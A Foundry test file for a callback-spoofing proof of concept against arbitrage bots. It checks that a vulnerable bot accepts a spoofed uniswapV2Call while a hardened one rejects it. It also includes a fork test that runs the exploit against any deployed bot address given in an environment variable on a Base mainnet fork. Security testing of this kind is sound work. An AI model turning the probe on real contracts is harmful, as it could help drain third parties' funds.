// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/CallbackSpoofingPoC.sol";

contract CallbackSpoofingTest is Test {
    VulnerableArbBot internal bot;
    HardenedArbBot internal hardened;
    CallbackSpoofingPoC internal poc;

    function setUp() public {
        bot = new VulnerableArbBot();
        hardened = new HardenedArbBot();
        poc = new CallbackSpoofingPoC(address(bot));
        vm.deal(address(bot), 10 ether);
    }

    function test_SpoofedCallbackUnlocksVulnerableBot() public {
        (bool ok,) = poc.exploitV2Callback(address(this), 1_000 ether, 0, abi.encode("spoofed"));
        assertTrue(ok, "callback should succeed on vulnerable bot");
        assertTrue(bot.unlocked(), "bot should accept spoofed callback");
        assertEq(bot.proceedBalance(), 1_000 ether);
    }

    function test_HardenedBotRejectsSpoof() public {
        poc.setTarget(address(hardened));
        (bool ok, bytes memory ret) =
            poc.exploitV2Callback(address(this), 1 ether, 0, bytes(""));
        assertFalse(ok, "hardened bot must reject");
        // revert data present
        assertGt(ret.length, 0);
    }

    function test_HardenedBotAllowsTrustedPair() public {
        address pair = address(0xBEEF);
        hardened.setPair(pair, true);
        vm.prank(pair);
        hardened.uniswapV2Call(address(this), 1, 0, "");
    }

    /// @dev Shadow-fork template: set FORK_URL / FORK_BLOCK and TARGET_BOT env.
    function testFork_ProbeTargetBotIfProvided() public {
        address target;
        try vm.envAddress("TARGET_BOT") returns (address t) {
            target = t;
        } catch {
            return; // skip when no target
        }
        if (target == address(0) || target.code.length == 0) return;

        string memory rpc = vm.envOr("FORK_URL", string("https://mainnet.base.org"));
        uint256 blockNum = vm.envOr("FORK_BLOCK", uint256(0));
        if (blockNum > 0) {
            vm.createSelectFork(rpc, blockNum);
        } else {
            vm.createSelectFork(rpc);
        }

        CallbackSpoofingPoC forkPoc = new CallbackSpoofingPoC(target);
        // Probe — success OR silent no-op both OK; we only log behavior
        (bool ok, bytes memory ret) =
            forkPoc.exploitV2Callback(address(this), 1e18, 0, abi.encode(uint256(1)));
        emit log_named_address("target", target);
        emit log_named_string("v2_callback_ok", ok ? "true" : "false");
        emit log_named_bytes("revert_or_ret", ret);
    }
}
